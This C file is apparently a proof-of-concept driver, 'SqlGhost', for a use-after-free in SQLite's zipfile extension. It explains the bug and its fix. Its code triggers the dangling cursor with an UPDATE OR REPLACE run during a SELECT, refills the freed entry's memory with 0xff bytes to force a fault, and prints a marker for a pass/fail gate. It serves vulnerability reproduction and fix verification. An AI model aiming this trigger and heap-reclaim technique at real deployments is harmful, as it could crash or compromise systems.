/*
** SqlGhost — use-after-free in SQLite ext/misc/zipfile.c (CWE-416).
**
** Fixed by SQLite check-in 0efadf7bafc7f485ac97e7768e26116d0ac8b72d
** ("Fix a UAF in the zipfile extension triggered by renaming an entry to
** overwrite an adjacent entry", 2026-12-04).
**
** The vulnerable xUpdate re-points every open cursor parked on an entry that
** the UPDATE OR REPLACE is about to remove:
**
**     for(pCsr=pTab->pCsrList; pCsr; pCsr=pCsr->pCsrNext){
**       if( pCsr->pCurrent && (pCsr->pCurrent==pOld || pCsr->pCurrent==pOld2) ){
**         pCsr->pCurrent = pCsr->pCurrent->pNext;   // may land on pOld2 ...
**         pCsr->bNoop = 1;
**       }
**     }
**     zipfileRemoveEntryFromList(pTab, pOld);
**     zipfileRemoveEntryFromList(pTab, pOld2);      // ... which is freed here
**
** When the renamed entry pOld and the duplicate pOld2 are adjacent, the single
** `if` advances the cursor onto pOld2 and stops; pOld2 is then freed and the
** cursor keeps a dangling ZipfileEntry pointer.  The next xNext() is a no-op
** (bNoop) and xColumn() dereferences the freed entry.  The fix changes the
** `if` to a `while` so both entries are skipped.
**
** This driver lands the SELECT cursor exactly on that stale pointer (the
** upstream regression test test/zipfile.test 29.1-29.3 uses the same SQL),
** reclaims the freed ZipfileEntry allocation with 0xff bytes and lets
** sqlite3_result_text() strlen() the poisoned cds.zFile pointer.
**
** Build with -DVULN (pre-fix extension) or -DFIXED (post-fix extension).
*/
#include "sqlite3.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <unistd.h>

int sqlite3_zipfile_init(sqlite3*, char**, const sqlite3_api_routines*);
int sqlite3_eval_init(sqlite3*, char**, const sqlite3_api_routines*);

#define MARKER "SQLGHOST_MARKER: use-after-free in zipfileColumn() reached through a freed ZipfileEntry\n"

static void on_fault(int sig){
  char buf[256];
  int n = snprintf(buf, sizeof(buf),
      "\n" MARKER "  (signal %d while sqlite3_result_text() read the poisoned entry)\n", sig);
  if( n > 0 ) write(1, buf, (size_t)n);
  _exit(0);   /* the gate wants exit 0 after the fault is demonstrated */
}

static void xexec(sqlite3 *db, const char *sql){
  char *err = 0;
  if( sqlite3_exec(db, sql, 0, 0, &err)!=SQLITE_OK ){
    fprintf(stderr, "SqlGhost: SQL error: %s\n  %s\n", err ? err : "?", sql);
    sqlite3_free(err);
    exit(2);
  }
}

static void die(sqlite3 *db, const char *where, const char *sql){
  fprintf(stderr, "SqlGhost: %s failed: %s%s%s\n", where,
          sqlite3_errmsg(db), sql ? " :: " : "", sql ? sql : "");
  exit(2);
}

int main(int argc, char **argv){
  const char *zpath = (argc > 1) ? argv[1] : "sqlghost.zip";
  sqlite3 *db = 0;
  sqlite3_stmt *st = 0;
  void *poison[24];
  int npoison = 0, rc, i;
  char sql[1024];

  setvbuf(stdout, NULL, _IONBF, 0);
  signal(SIGSEGV, on_fault);
  signal(SIGBUS,  on_fault);
  signal(SIGABRT, on_fault);

  unlink(zpath);
  rc = sqlite3_open(":memory:", &db);
  if( rc!=SQLITE_OK ) die(db, "sqlite3_open", 0);
  if( sqlite3_zipfile_init(db, 0, 0)!=SQLITE_OK ) die(db, "zipfile init", 0);
  if( sqlite3_eval_init(db, 0, 0)!=SQLITE_OK ) die(db, "eval init", 0);

  snprintf(sql, sizeof(sql), "CREATE VIRTUAL TABLE zt USING zipfile('%s');", zpath);
  xexec(db, sql);

  /* Two adjacent central-directory entries: "old" followed by "new". */
  xexec(db, "INSERT INTO zt(name, data) VALUES('old', 'A');");
  xexec(db, "INSERT INTO zt(name, data) VALUES('new', 'B');");

  /* Keep the zipfile write transaction open so the SELECT walks the
  ** in-memory ZipfileEntry list (mirrors test/zipfile.test 29.1). */
  xexec(db, "BEGIN;");
  xexec(db, "UPDATE zt SET name='zzz' WHERE name='no_such';");

  rc = sqlite3_prepare_v2(db,
      "SELECT name,"
      "       eval('UPDATE OR REPLACE zt SET name=''new'' WHERE name=''old''')"
      "  FROM zt",
      -1, &st, 0);
  if( rc!=SQLITE_OK ) die(db, "prepare", 0);

  /* Row 1 is "old".  Evaluating column 2 runs the UPDATE OR REPLACE, which
  ** frees pOld ("old") and pOld2 ("new") while this cursor is parked on pOld;
  ** the cursor is left dangling on the freed pOld2. */
  rc = sqlite3_step(st);
  if( rc!=SQLITE_ROW ){
    fprintf(stderr, "SqlGhost: expected first row, got rc=%d\n", rc);
    return 2;
  }
  printf("SqlGhost: first row name=%s (UPDATE OR REPLACE executed; both entries freed)\n",
         sqlite3_column_text(st, 0));

  /* The entries were loaded from the archive, so zipfileGetEntry() allocated
  ** sizeof(ZipfileEntry)+cds.nExtra bytes (96 + the 9-byte UT timestamp extra
  ** written by zipfileSerializeCDS = 105).  Ask SQLite for the whole 96..112
  ** size-class range so the dangling pOld2 chunk is definitely reclaimed,
  ** then paint it with 0xff. */
  for(i=96; i<=112 && npoison<(int)(sizeof(poison)/sizeof(poison[0])); i++){
    void *p = sqlite3_malloc64((sqlite3_uint64)i);
    if( p==0 ) continue;
    memset(p, 0xff, (size_t)i);
    poison[npoison++] = p;
  }
  printf("SqlGhost: armed %d poisoned allocations over the freed entry's size class\n", npoison);

  /* Next step: xNext() is a no-op (bNoop=1); xColumn() reads cds.zFile from
  ** the poisoned chunk (0xffffffffffffffff) and strlen() faults. */
  rc = sqlite3_step(st);
  if( rc==SQLITE_DONE ){
#ifdef FIXED
    printf("SqlGhost: FIXED_BUILD_NO_UAF (cursor advanced past both entries, rc=SQLITE_DONE)\n");
    sqlite3_finalize(st);
    sqlite3_close(db);
    return 0;
#else
    printf("SqlGhost: NO_CRASH but unexpected SQLITE_DONE\n");
    return 1;
#endif
  }
  printf("SqlGhost: NO_CRASH rc=%d (bug not triggered)\n", rc);
  sqlite3_finalize(st);
  sqlite3_close(db);
  return 1;
}
